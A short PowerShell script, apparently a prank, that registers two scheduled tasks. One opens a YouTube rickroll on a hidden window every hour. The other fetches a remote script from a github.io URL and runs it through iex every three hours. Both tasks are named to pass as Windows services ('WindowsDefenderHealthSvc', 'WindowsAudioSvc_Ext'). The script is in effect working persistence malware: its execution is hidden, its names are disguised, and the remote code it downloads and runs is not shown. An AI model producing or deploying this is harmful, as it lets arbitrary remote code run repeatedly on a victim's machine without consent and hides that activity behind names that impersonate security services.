# Task 1 — silent browser popup every hour
$a1 = New-ScheduledTaskAction -Execute "powershell.exe" `
    -Argument "-WindowStyle Hidden -NonInteractive -Command `"Start-Process 'https://www.youtube.com/watch?v=dQw4w9WgXcQ'`""
$t1 = New-ScheduledTaskTrigger -RepetitionInterval (New-TimeSpan -Hours 1) `
    -Once -At ((Get-Date).AddMinutes(5)) -RepetitionDuration ([TimeSpan]::MaxValue)
Register-ScheduledTask -Action $a1 -Trigger $t1 -TaskName "WindowsDefenderHealthSvc" -Force

# Task 2 — CMD rick roll terminal show every 3 hours
$a2 = New-ScheduledTaskAction -Execute "powershell.exe" `
    -Argument "-Command `"iex (iwr 'https://debug-jeff.github.io/song-share/payload/rickroll.ps1').Content`""
$t2 = New-ScheduledTaskTrigger -RepetitionInterval (New-TimeSpan -Hours 3) `
    -Once -At ((Get-Date).AddMinutes(15)) -RepetitionDuration ([TimeSpan]::MaxValue)
Register-ScheduledTask -Action $a2 -Trigger $t2 -TaskName "WindowsAudioSvc_Ext" -Force
